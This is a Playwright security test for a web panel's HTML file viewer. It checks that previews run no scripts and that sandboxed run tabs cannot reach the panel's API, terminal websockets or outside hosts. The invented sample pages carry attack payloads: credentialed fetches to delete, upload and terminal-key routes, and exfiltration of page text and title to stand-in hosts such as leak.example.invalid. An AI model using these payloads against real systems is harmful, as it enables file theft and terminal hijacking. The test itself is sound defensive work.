"""Headless check of HTML files: the viewer draws them with scripts off and fetches nothing; Run opens a
tab of its own where the file's scripts run in an opaque origin with the network blocked except WebRTC (both say a
hostile file can still reach outside servers through WebRTC and leak a name lookup); a file that names outside addresses, STUN or TURN servers
included, or makes peer connections (WebRTC) shows them first, and only "Accept and run" opens the
network. From the run
tab every panel API route refuses (fetch with credentials, no-cors, a form, img and script tags, the
terminal's and the events' websockets), with the page's real CSP (nothing even leaves) and with a CSP
opened on purpose (the gate refuses each request); the frame cannot navigate out, open a window or move
the tab; a script that never ends leaves the panel's tab responsive. run.sh drives it (third argument
"html").

    html.py samples ROOTS_DIR                     invented files under ROOTS_DIR/{projects,other}
    html.py run BASE_URL DEV_ENV OUT_DIR ROOTS_DIR

The Projects file explorer and the Files view, at 1440 and 390 px, in Playwright's Chromium. The browser
talks to a small proxy on BASE_URL's port + 1 that plays nginx: it adds the secret and the identity to
every request and websocket (as a client certificate gets any page's request in), sets nginx's
X-Frame-Options: DENY, and records what reached the backend and its answer. Outside addresses are
.invalid names: the browser's attempts are recorded, a CSP block counted apart. Screenshots go to
OUT_DIR; exit 1 on any failed line.
"""
import asyncio
import json
import os
import pathlib
import re
import shutil
import sys
import time
from urllib.parse import urlsplit

results: list[tuple[bool, str]] = []
DIR = "projects/demo-media/html"

# Every kind of API request a page can make; each must be refused (or never sent).
API_CALLS = [
    ["GET", "/api/health"], ["GET", "/api/whoami"], ["GET", "/api/instance"], ["GET", "/api/sessions"],
    ["GET", "/api/panes/1/capture"], ["GET", "/api/files/list?path="], ["GET", "/api/files/list?path=demo-media/html"],
    ["GET", "/api/files/text?path=demo-media/html/secret.txt"], ["GET", "/api/files/download?path=demo-media/html/secret.txt"],
    ["GET", "/api/files/stat?path=demo-media/html/secret.txt"], ["GET", "/api/files/html/hosts?path=demo-media/html/cdn.html"],
    ["GET", "/api/files/html/run?path=demo-media/html/cdn.html&net=1"], ["GET", "/api/system/data"], ["GET", "/api/decisions"],
    ["GET", "/api/projects"], ["GET", "/api/storage/mounts"],
    ["POST", "/api/sessions", '{"name":"x"}', "application/json"], ["POST", "/api/panes/1/keys", '{"keys":"x"}', "application/json"],
    ["POST", "/api/files/mkdir", '{"path":"demo-media/html/made"}', "application/json"],
    ["POST", "/api/files/upload?dir=demo-media/html&name=up.txt", "x", "application/octet-stream"],
    ["PUT", "/api/files/text", '{"path":"demo-media/html/secret.txt","content":"x","base":null}', "application/json"],
    ["POST", "/api/files/delete", '{"path":"demo-media/html/secret.txt","confirm":"secret.txt"}', "text/plain"],
    ["DELETE", "/api/sessions/1"],
]
ATTACK = """<!doctype html><meta charset=utf-8><title>attack</title><p id=mark>static</p><pre id=out>{}</pre>
<script>
const out = {}; let pending = 0;
const note = (k, v) => { out[k] = v; document.getElementById('out').textContent = JSON.stringify(out); };
document.getElementById('mark').textContent = 'ran';
const wait = (k, p) => { pending++; p.then((v) => note(k, v), (e) => note(k, 'error ' + e.name)).finally(() => { if (!--pending) note('done', 1); }); };
note('origin', String(self.origin));
try { note('cookie', 'read ' + document.cookie.length); } catch (e) { note('cookie', 'throws ' + e.name); }
try { localStorage.setItem('x', '1'); note('storage', 'ok'); } catch (e) { note('storage', 'throws ' + e.name); }
try { note('open', String(window.open('https://popup.example.invalid/'))); } catch (e) { note('open', 'throws ' + e.name); }
try { top.location.href = 'https://top.example.invalid/'; note('top', 'no error'); } catch (e) { note('top', 'throws ' + e.name); }
try { note('parent', String(parent.document.title)); } catch (e) { note('parent', 'throws ' + e.name); }
for (const [m, p, body, ct] of CALLS) wait(m + ' ' + p, fetch(p, { method: m, credentials: 'include', headers: ct ? { 'Content-Type': ct } : {}, body }).then((r) => 'status ' + r.status));
wait('no-cors', fetch('/api/files/list?path=', { mode: 'no-cors', credentials: 'include' }).then((r) => r.type));
wait('img', new Promise((ok, no) => { const i = new Image(); i.onload = () => ok('load'); i.onerror = () => ok('error'); i.src = '/api/files/raw?path=demo-media/html/pic.png'; }));
wait('script', new Promise((ok) => { const s = document.createElement('script'); s.onload = () => ok('load'); s.onerror = () => ok('error'); s.src = '/api/files/text?path=demo-media/html/secret.txt'; document.head.append(s); }));
for (const p of ['/ws/term/1', '/ws/events']) wait('ws ' + p, new Promise((ok) => { try { const w = new WebSocket((location.protocol === 'https:' ? 'wss://' : 'ws://') + location.host + p); w.onopen = () => ok('open'); w.onerror = () => ok('error'); } catch (e) { ok('throws ' + e.name); } }));
wait('outside', fetch('https://leak.example.invalid/x?d=' + encodeURIComponent(document.body.innerText)).then((r) => 'status ' + r.status));
const f = document.createElement('form'); f.method = 'post'; f.action = '/api/files/mkdir'; f.target = '_self';
document.body.append(f); try { f.submit(); note('form', 'submitted'); } catch (e) { note('form', 'throws ' + e.name); }
</script>"""
CDN = """<!doctype html><meta charset=utf-8><title>cdn</title>
<link rel=stylesheet href="https://fonts.example.invalid/css"><style>body{background:url(https://bg.example.invalid/p.png)}</style>
<p id=mark>static</p><img src="https://cdn.example.invalid/a.png"><script src="https://cdn.example.invalid/lib.js"></script>
<script>document.getElementById('mark').textContent = 'ran';
fetch('https://api.example.invalid/data').then((r) => r.text()).then((t) => { document.getElementById('mark').textContent = 'fetched ' + t; }, (e) => { document.getElementById('mark').textContent = 'blocked ' + e.name; });</script>"""
NAV_OUT = """<!doctype html><meta charset=utf-8><meta http-equiv=refresh content="1;url=https://refresh.example.invalid/r"><title>nav</title>
<p id=mark>static</p><a id=a href="https://link.example.invalid/l" target=_self>out</a>
<script>document.getElementById('mark').textContent = 'ran';
setTimeout(() => { location.href = 'https://leak.example.invalid/self?d=' + encodeURIComponent(document.title); }, 300);
setTimeout(() => document.getElementById('a').click(), 600);</script>"""
NAV_API = """<!doctype html><meta charset=utf-8><title>navapi</title><p id=mark>static</p>
<script>document.getElementById('mark').textContent = 'ran';
setTimeout(() => { location.href = '/api/files/html/body?path=demo-media/html/cdn.html&net=1'; }, 300);</script>"""
STUN = """<!doctype html><meta charset=utf-8><title>stun</title><p id=mark>static</p>
<script>new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.example.invalid:3478' }, { urls: 'turns:relay.example.invalid:5349?transport=tcp' }] });
document.getElementById('mark').textContent = 'ran';</script>"""
RTC = """<!doctype html><meta charset=utf-8><title>rtc</title><p id=mark>static</p>
<script>const P = window['webkit' + 'RTCPeerConnection'] || window.RTCPeerConnection; document.getElementById('mark').textContent = 'ran ' + typeof P;</script>"""
SPIN = "<!doctype html><meta charset=utf-8><title>spin</title><p>spinning</p><script>setTimeout(() => { for (;;) {} }, 200);</script>"
REPORT = "<!doctype html><meta charset=utf-8><title>report</title><h1>Weekly report</h1><p id=mark>static</p><canvas id=c width=200 height=80></canvas><script>document.getElementById('mark').textContent = 'ran ' + (1 + 1); document.getElementById('c').getContext('2d').fillRect(0, 0, 50, 50);</script>"


def make_samples(roots: pathlib.Path) -> None:
    """Invented pages, one per attack, and a file the pages try to read."""
    d = roots / DIR
    d.mkdir(parents=True, exist_ok=True)
    (d / "attack.html").write_text(ATTACK.replace("CALLS", json.dumps(API_CALLS)))
    (d / "cdn.html").write_text(CDN)
    (d / "nav-out.html").write_text(NAV_OUT)
    (d / "nav-api.html").write_text(NAV_API)
    (d / "spin.html").write_text(SPIN)
    (d / "stun.html").write_text(STUN)
    (d / "rtc.html").write_text(RTC)
    (d / "report.htm").write_text(REPORT)
    (d / "big.html").write_text("<!doctype html><title>big</title><p id=mark>static</p><script>document.getElementById('mark').textContent='ran'</script>" + "<p>" + "x" * 3_000_000 + "</p>")
    (d / "secret.txt").write_text("an invented secret the pages must not read\n")
    other = roots / "other/html"
    other.mkdir(parents=True, exist_ok=True)
    for n in os.listdir(d):
        shutil.copy(d / n, other / n)


if sys.argv[1:2] == ["samples"]:
    make_samples(pathlib.Path(sys.argv[2]))
    raise SystemExit(0)

from playwright.async_api import async_playwright  # noqa: E402

BACKEND, DEV_ENV, OUT, ROOTS = sys.argv[2], pathlib.Path(sys.argv[3]), pathlib.Path(sys.argv[4]), pathlib.Path(sys.argv[5])
OUT.mkdir(parents=True, exist_ok=True)
SECRET = next(ln.split("=", 1)[1] for ln in DEV_ENV.read_text().splitlines() if ln.startswith("PANESCOPE_SECRET="))
_pw = sorted((pathlib.Path.home() / ".cache/ms-playwright").glob("chromium-*/chrome-linux*/chrome"))
CHROME = os.environ.get("PANESCOPE_CHROME") or (str(_pw[-1]) if _pw else None)
UP_PORT = int(urlsplit(BACKEND).port)
PORT = UP_PORT + 1  # the browser talks to the proxy; run.sh set the backend's allowed origin to it
BASE = f"http://127.0.0.1:{PORT}"
# The run tab's CSP opened on purpose (the second part of each run below): then nothing but the gate stands between the page and the API.
OPEN_CSP = "sandbox allow-scripts; default-src http: https: ws: wss: data: blob: 'unsafe-inline' 'unsafe-eval'; frame-ancestors 'self'"


class Proxy:
    """Plays the reverse proxy (nginx): adds the secret and the identity to every request and websocket
    the browser sends, as a signed-in user's certificate makes nginx do for any page's request. Records
    each request (method, path, Origin, Sec-Fetch-Site, the backend's status). ``open_csp`` replaces the
    CSP of the file's own answer (``/api/files/html/body``) with :data:`OPEN_CSP`; nginx's
    ``X-Frame-Options: DENY`` is added to every answer, as a proxy that sets it everywhere would."""

    def __init__(self) -> None:
        self.seen: list[dict] = []
        self.open_csp = False

    async def handle(self, reader, writer) -> None:
        try:
            head = await reader.readuntil(b"\r\n\r\n")
        except (asyncio.IncompleteReadError, asyncio.LimitOverrunError, ConnectionError):
            writer.close()
            return
        lines = head.decode("latin-1").split("\r\n")[:-2]
        method, target = lines[0].split(" ")[:2]
        h = {}
        keep = []
        for ln in lines[1:]:
            k, _, v = ln.partition(":")
            h[k.strip().lower()] = v.strip()
            if k.strip().lower() not in ("x-panescope-secret", "x-auth-email", "x-auth-cert-subject", "connection", "keep-alive"):
                keep.append(ln)
        upgrade = "upgrade" in h
        keep += ([f"Connection: {h.get('connection', 'Upgrade')}"] if upgrade else ["Connection: close"])
        keep += [f"X-Panescope-Secret: {SECRET}", "X-Auth-Email: dev@localhost"]
        rec = {"method": method, "path": target, "origin": h.get("origin"), "site": h.get("sec-fetch-site"),
               "dest": h.get("sec-fetch-dest"), "ws": upgrade, "status": None}
        self.seen.append(rec)
        ur, uw = await asyncio.open_connection("127.0.0.1", UP_PORT, limit=1 << 20)
        uw.write(("\r\n".join([lines[0], *keep]) + "\r\n\r\n").encode("latin-1"))

        async def up() -> None:
            try:
                while (b := await reader.read(65536)):
                    uw.write(b)
                    await uw.drain()
            except ConnectionError:
                pass
            finally:
                if not upgrade:
                    pass

        async def down() -> None:
            try:
                rh = await ur.readuntil(b"\r\n\r\n")
                rl = rh.decode("latin-1").split("\r\n")
                rec["status"] = int(rl[0].split(" ")[1])
                out = [rl[0]]
                for ln in rl[1:-2]:
                    k = ln.partition(":")[0].strip().lower()
                    if self.open_csp and target.startswith("/api/files/html/body") and k == "content-security-policy":
                        ln = f"Content-Security-Policy: {OPEN_CSP}"
                    out.append(ln)
                if not upgrade:
                    out.append("X-Frame-Options: DENY")
                writer.write(("\r\n".join(out) + "\r\n\r\n").encode("latin-1"))
                while (b := await ur.read(65536)):
                    writer.write(b)
                    await writer.drain()
            except (asyncio.IncompleteReadError, ConnectionError):
                pass

        t_up = asyncio.ensure_future(up())
        await down()
        t_up.cancel()
        for w in (writer, uw):
            try:
                w.close()
            except Exception:  # noqa: BLE001
                pass


PROXY = Proxy()
RUN_PATHS = ("/api/files/html/run", "/api/files/html/body")


def ok(cond: bool, what: str) -> None:
    results.append((bool(cond), what))
    print(("PASS " if cond else "FAIL ") + what, flush=True)


async def open_file(page, name: str) -> None:
    await page.get_by_role("list", name="Folder contents").get_by_text(name, exact=True).first.click()
    await page.wait_for_function("n => new URLSearchParams(location.search).get('file')?.endsWith(n)", arg=name)


async def back_to_list(page, wide: bool) -> None:
    if not wide:
        await page.get_by_role("button", name="Close file").click()


def inner(run_page):
    """The run tab's frame (the file), not its own outer page."""
    frames = [f for f in run_page.frames if f != run_page.main_frame]
    return frames[0] if frames else None


def from_run_tab(since: int) -> list[dict]:
    """What reached the backend after ``since`` from a page of no origin or another site: the run tab's frame."""
    return [r for r in PROXY.seen[since:] if r["origin"] == "null" or r["site"] not in (None, "same-origin", "none")]


async def run(width: int, height: int, how: str, p) -> None:
    tag = f"{how}-{width}"
    wide = width >= 1024
    disk = ROOTS / (DIR if how == "projects" else "other/html")
    browser = await p.chromium.launch(executable_path=CHROME)
    ctx = await browser.new_context(viewport={"width": width, "height": height})
    outside: list[tuple[str, str]] = []  # (url, failure) of every request the browser sent to an address that is not the panel

    def on_req(r):
        if not r.url.startswith(("http://127.0.0.1", "ws://127.0.0.1", "data:", "blob:", "about:")):
            outside.append((r.url, "sent"))
    def on_fail(r):
        if not r.url.startswith(("http://127.0.0.1", "data:", "blob:", "about:")):
            outside.append((r.url, r.failure or "?"))
    ctx.on("request", on_req)
    ctx.on("requestfailed", on_fail)

    def left() -> set[str]:  # hosts a request really went to (a CSP block never leaves the browser)
        blocked = {u for u, f in outside if f == "csp" or "BLOCKED_BY_CSP" in f.upper()}  # Playwright's word for a CSP block
        return {urlsplit(u).hostname for u, f in outside if f == "sent" and u not in blocked}

    page = await ctx.new_page()
    js: list[str] = []
    page.on("request", lambda r: r.url.endswith(".js") and js.append(r.url.rsplit("/", 1)[-1]))
    if how == "projects":
        await page.goto(BASE + "/projects")
        await page.get_by_text("demo-media", exact=True).first.click()
        await page.get_by_role("link", name="Browse files").first.click()
        await page.wait_for_url("**/files**")
        await page.get_by_role("list", name="Folder contents").get_by_text("html", exact=True).first.click()
    else:
        await page.goto(BASE + "/files?root=other&path=html")
    await page.get_by_role("list", name="Folder contents").get_by_text("attack.html", exact=True).wait_for()
    ok(not any(re.match(r"html-[\w-]+\.js$", f) for f in js), f"{tag}: no html chunk before an HTML file is opened")

    async def preview(name: str):
        await open_file(page, name)
        fr = page.locator("iframe[data-viewer=html]")
        await fr.wait_for(timeout=15_000)
        await page.wait_for_timeout(700)
        return await (await fr.element_handle()).content_frame()

    async def run_tab(selector: str, ready: str | None = None):
        async with ctx.expect_page(timeout=15_000) as info:
            await page.locator(selector).first.click()
        rp = await info.value
        await rp.wait_for_load_state("domcontentloaded")
        for _ in range(100):
            if inner(rp) is not None:
                break
            await asyncio.sleep(0.05)
        if ready:
            await inner(rp).wait_for_function(ready, timeout=15_000)
        return rp

    # 1. The preview runs nothing and fetches nothing; Run asks first; offline, nothing reaches the API or outside.
    outside.clear()
    fr = await preview("attack.html")
    ok(any(re.match(r"html-[\w-]+\.js$", f) for f in js), f"{tag}: the html chunk loads with an HTML file")
    sandbox = await page.locator("iframe[data-viewer=html]").get_attribute("sandbox")
    state = await fr.evaluate("() => [document.getElementById('mark').textContent, document.scripts.length, document.getElementById('out').textContent]")
    ok(sandbox == "" and state == ["static", 0, "{}"], f"{tag}: the preview runs nothing (sandbox={sandbox!r}, mark/scripts/out={state})")
    await page.screenshot(path=str(OUT / f"{tag}-1-preview.png"))
    await page.locator("[data-run=ask]").wait_for(timeout=10_000)
    await page.locator("[data-run=ask]").click()
    warn = await page.locator("[data-run-warning]").inner_text()
    ok("leak.example.invalid" in warn and "popup.example.invalid" in warn, f"{tag}: the warning lists the file's outside hosts ({' '.join(warn.split())[:120]}…)")
    await page.screenshot(path=str(OUT / f"{tag}-2-warning.png"))
    mark0 = len(PROXY.seen)
    rp = await run_tab("[data-run-warning] [data-run=offline]", "() => JSON.parse(document.getElementById('out').textContent).done === 1")
    await asyncio.sleep(0.5)
    res = json.loads(await inner(rp).evaluate("() => document.getElementById('out').textContent"))
    mark = await inner(rp).evaluate("() => document.getElementById('mark').textContent")
    head = await rp.evaluate("() => document.querySelector('header')?.innerText")
    ok(mark == "ran" and res.get("origin") == "null", f"{tag}: Run: the file's scripts run, in an opaque origin ({mark}, origin {res.get('origin')}; bar: {' '.join((head or '').split())!r})")
    ok(res.get("cookie", "").startswith("throws") and res.get("storage", "").startswith("throws"), f"{tag}: no cookie and no storage ({res.get('cookie')}, {res.get('storage')})")
    ok(res.get("open") == "null" and res.get("parent", "").startswith("throws"), f"{tag}: no window opens, the outer page is out of reach ({res.get('open')}, {res.get('parent')})")
    ok(rp.url.startswith(BASE + "/api/files/html/run"), f"{tag}: the tab was not navigated ({rp.url[:70]})")
    fetched = {k: v for k, v in res.items() if k.split(" ")[0] in ("GET", "POST", "PUT", "DELETE") or k in ("no-cors", "img", "script", "outside")}
    ok(all(v.startswith("error") for v in fetched.values()) and len(fetched) == len(API_CALLS) + 4,
       f"{tag}: offline, every fetch, img and script fails ({len(fetched)}: {sorted(set(fetched.values()))})")
    ok(res.get("ws /ws/term/1") == "error" and res.get("ws /ws/events") == "error", f"{tag}: offline, both websockets fail")
    sent = [f"{r['method']} {r['path'].split('?')[0]}" for r in PROXY.seen[mark0:] if not r["path"].startswith(RUN_PATHS)]
    ok(sent == [], f"{tag}: offline, the run tab sends nothing to the panel but its own two pages: the CSP stops each request first ({sent[:4]})")
    ok(not left(), f"{tag}: nothing outside fetched by the preview or the offline run ({sorted(left())})")
    await rp.screenshot(path=str(OUT / f"{tag}-3-run-offline.png"))
    await rp.close()

    # 2. The same attacks with the run tab's CSP opened on purpose: every request reaches the gate and is refused.
    PROXY.open_csp = True
    await page.locator("[data-run=ask]").click()
    mark0 = len(PROXY.seen)
    rp = await run_tab("[data-run-warning] [data-run=offline]", "() => JSON.parse(document.getElementById('out').textContent).done === 1")
    await asyncio.sleep(0.5)
    res = json.loads(await inner(rp).evaluate("() => document.getElementById('out').textContent"))
    PROXY.open_csp = False
    foreign = [r for r in from_run_tab(mark0)]
    paths = {r["path"].split("?")[0] for r in foreign}
    want = {c[1].split("?")[0] for c in API_CALLS} | {"/api/files/raw", "/api/files/text", "/ws/term/1", "/ws/events"}
    bad = [f"{r['method']} {r['path'][:50]} {r['status']}" for r in foreign if r["status"] != 403]
    ok(foreign and not bad and want <= paths,
       f"{tag}: CSP opened: every API route the page tries reaches the gate and answers 403 ({len(foreign)} requests, {sum(r['ws'] for r in foreign)} websockets; not 403: {bad[:4]}; not tried: {sorted(want - paths)})")
    ok(all(r["origin"] == "null" or r["site"] == "cross-site" for r in foreign), f"{tag}: CSP opened: the browser marks each one (Origin null or Sec-Fetch-Site cross-site)")
    own = [f"{r['method']} {r['path'].split('?')[0]} {r['status']}" for r in PROXY.seen[mark0:] if r not in foreign]
    ok(all(x.split(" ")[1] in RUN_PATHS and x.endswith(" 200") for x in own), f"{tag}: CSP opened: only the run page and its frame's body were served ({own})")
    print(json.dumps({"tag": tag, "refused": sorted({f"{r['method']} {r['path'].split('?')[0]}" for r in foreign})}), flush=True)
    got = {k: v for k, v in res.items() if k.split(" ")[0] in ("GET", "POST", "PUT", "DELETE")}
    ok(all(v.startswith("error") for v in got.values()), f"{tag}: CSP opened: the page reads no answer ({sorted(set(got.values()))})")
    ok(res.get("img") == "error" and res.get("script") == "error", f"{tag}: CSP opened: img and script tags get nothing ({res.get('img')}, {res.get('script')}, no-cors {res.get('no-cors')})")
    ok(res.get("ws /ws/term/1") == "error" and res.get("ws /ws/events") == "error", f"{tag}: CSP opened: the terminal's and events' websockets are refused")
    ok(not any(r["method"] in ("POST", "PUT", "DELETE") and r["status"] != 403 for r in PROXY.seen[mark0:]), f"{tag}: CSP opened: no form or mutation passes the gate (form: {res.get('form')})")
    ok(not (disk / "made").exists() and not (disk / "up.txt").exists() and (disk / "secret.txt").read_text().startswith("an invented"),
       f"{tag}: nothing in the folder was made, uploaded, changed or deleted")
    await rp.close()
    await back_to_list(page, wide)

    # 3. Outside addresses: none before Accept; after Accept the page reaches them.
    outside.clear()
    await preview("cdn.html")
    ok(not left(), f"{tag}: the preview of a page with outside addresses fetches none ({sorted(left())}; {outside[:6]})")
    await page.locator("[data-run=ask]").click()
    warn = await page.locator("[data-run-warning]").inner_text()
    hosts = {"api.example.invalid", "bg.example.invalid", "cdn.example.invalid", "fonts.example.invalid"}
    ok(all(h in warn for h in hosts), f"{tag}: the warning lists {sorted(hosts)}")
    await page.get_by_role("button", name="Cancel").click()
    ok(not left() and len(ctx.pages) == 1, f"{tag}: Cancel opens nothing and fetches nothing")
    await page.locator("[data-run=ask]").click()
    rp = await run_tab("[data-run-warning] [data-run=offline]", "() => document.getElementById('mark').textContent.startsWith('blocked')")
    await asyncio.sleep(0.5)
    ok(not left(), f"{tag}: Run offline fetches nothing outside ({sorted(left())}; {outside[:12]})")
    await rp.close()
    await page.locator("[data-run=ask]").click()
    outside.clear()
    rp = await run_tab("[data-run-warning] [data-run=net]", "() => /^(fetched|blocked)/.test(document.getElementById('mark').textContent)")
    await asyncio.sleep(1)
    ok(left() == hosts and rp.url.endswith("net=1"), f"{tag}: after Accept the page reaches its hosts and no other ({sorted(left())})")
    await rp.screenshot(path=str(OUT / f"{tag}-4-run-net.png"))
    await rp.close()
    await back_to_list(page, wide)

    # 4. Even with the network accepted the frame cannot navigate out (itself, a link, a refresh) or move the tab.
    outside.clear()
    await preview("nav-out.html")
    await page.locator("[data-run=ask]").click()
    rp = await run_tab("[data-run-warning] [data-run=net]", "() => document.getElementById('mark').textContent === 'ran'")
    await asyncio.sleep(2.5)
    ok(not left() and rp.url.startswith(BASE + "/api/files/html/run") and inner(rp) is not None,
       f"{tag}: after Accept still no navigation out of the frame or the tab ({sorted(left())}, {rp.url[:60]})")
    await rp.close()
    await back_to_list(page, wide)

    # 5. A script that never ends stalls its own tab, not the panel's.
    await preview("spin.html")
    async with ctx.expect_page(timeout=15_000) as info:
        await page.locator("[data-run=offline]").click()
    rp = await info.value
    await asyncio.sleep(1.5)
    busy = False
    try:
        f = inner(rp)
        if f:
            await asyncio.wait_for(f.evaluate("1"), 2)
    except asyncio.TimeoutError:
        busy = True
    t0 = time.monotonic()
    gap = await asyncio.wait_for(page.evaluate("() => new Promise((r) => { const t = performance.now(); setTimeout(() => r(performance.now() - t), 100); })"), 5)
    await page.get_by_role("button", name="Source").click()
    await page.locator(".cm-editor").wait_for(timeout=5_000)
    took = time.monotonic() - t0
    ok(busy and gap < 400 and took < 5, f"{tag}: with the run tab spinning (busy {busy}), the panel's tab answers (timer {gap:.0f} ms for 100, Source in {took:.1f} s)")
    await page.get_by_role("button", name="Rendered").click()
    await page.screenshot(path=str(OUT / f"{tag}-5-spin-panel.png"))
    try:
        await asyncio.wait_for(rp.close(run_before_unload=False), 10)
    except asyncio.TimeoutError:
        ok(False, f"{tag}: the spinning tab closes")
    await back_to_list(page, wide)

    # 6. WebRTC: literal STUN and TURN servers, and a peer connection built at run time, get the warning.
    await preview("stun.html")
    await page.locator("[data-run=ask]").click()
    warn = await page.locator("[data-run-warning]").inner_text()
    want = ["WebRTC (peer connections)", "stun.example.invalid:3478", "relay.example.invalid:5349", "Run offline keeps the network blocked except WebRTC"]
    ok(all(w in warn for w in want), f"{tag}: stun.html: the warning lists WebRTC and its servers ({' '.join(warn.split())[:160]}…)")
    await page.get_by_role("button", name="Cancel").click()
    await back_to_list(page, wide)
    await preview("rtc.html")
    await page.locator("[data-run=ask]").click()
    warn = await page.locator("[data-run-warning]").inner_text()
    ok("WebRTC (peer connections)" in warn, f"{tag}: rtc.html (no address in the text): the warning lists WebRTC")
    await page.get_by_role("button", name="Cancel").click()
    await back_to_list(page, wide)

    # 7. A file too large for the preview still runs; a plain report runs; both bars say what the blocked network leaves.
    LEAK_NOTE = "network blocked except WebRTC: a hostile file can still reach outside servers through WebRTC and leak a name lookup"
    await open_file(page, "big.html")
    await page.locator("[data-viewer=html-frame]").wait_for(timeout=15_000)
    txt = await page.locator("[data-viewer=html-frame]").inner_text()
    rp = await run_tab("[data-run=offline]", "() => document.getElementById('mark').textContent === 'ran'")
    ok("up to 2 MiB" in txt, f"{tag}: big.html: no preview, Run works")
    await rp.close()
    await back_to_list(page, wide)
    await preview("report.htm")
    bar = await page.locator("[data-viewer=html-frame]").inner_text()
    rp = await run_tab("[data-run=offline]", "() => document.getElementById('mark').textContent === 'ran 2'")
    head = await rp.locator("header").inner_text()
    ok(True, f"{tag}: report.htm runs")
    ok(LEAK_NOTE in bar and LEAK_NOTE in head and "closed" not in bar + head, f"{tag}: the viewer's bar and the run tab say the network is blocked and a name lookup can leak ({head})")
    await rp.screenshot(path=str(OUT / f"{tag}-6-report.png"))
    await rp.close()
    await browser.close()


async def nav_api(p) -> None:
    """The frame navigates itself into the API (another file's body with the network open): refused.
    The body route typed as an address of its own: refused."""
    browser = await p.chromium.launch(executable_path=CHROME)
    ctx = await browser.new_context()
    page = await ctx.new_page()
    await page.goto(BASE + "/files?root=other&path=html&file=html/nav-api.html")
    await page.locator("[data-run=offline]").wait_for(timeout=15_000)
    mark0 = len(PROXY.seen)
    async with ctx.expect_page() as info:
        await page.locator("[data-run=offline]").click()
    rp = await info.value
    await asyncio.sleep(2)
    nav = [r for r in PROXY.seen[mark0:] if "cdn.html" in r["path"]]
    f = inner(rp)
    text = await f.evaluate("() => document.body.innerText") if f else ""
    ok(nav and all(r["status"] == 403 and r["site"] == "cross-site" for r in nav) and "ran" not in text and rp.url.endswith("net=0"),
       f"nav-api: the frame's own navigation into the API is refused ({[(r['path'][:40], r['status'], r['site']) for r in nav]}, frame text {text[:50]!r})")
    r = await page.goto(BASE + "/api/files/html/body?root=other&path=html/report.htm")
    ok(r.status == 403 and "Weekly report" not in await page.content(), f"body as a tab of its own: {r.status}")
    await browser.close()


async def main() -> int:
    server = await asyncio.start_server(PROXY.handle, "127.0.0.1", PORT, limit=1 << 20)
    try:
        async with async_playwright() as p:
            for how in ("projects", "files"):
                for w, h in ((1440, 900), (390, 844)):
                    await run(w, h, how, p)
            await nav_api(p)
    finally:
        server.close()
    log = (OUT / "backend.log").read_text(errors="replace") if (OUT / "backend.log").exists() else ""
    ws = [ln for ln in log.splitlines() if "reject ws /ws/term/1" in ln and "origin null" in ln]
    ok(len(ws) >= 4, f"the backend logged each refused terminal websocket from a run tab ({len(ws)})")
    ok(not [ln for ln in log.splitlines() if "Traceback" in ln or " ERROR " in ln], "no error in the backend's log")
    bad = [w for good, w in results if not good]
    print(f"\n{len(results) - len(bad)} of {len(results)} passed")
    return 1 if bad else 0


raise SystemExit(asyncio.run(main()))
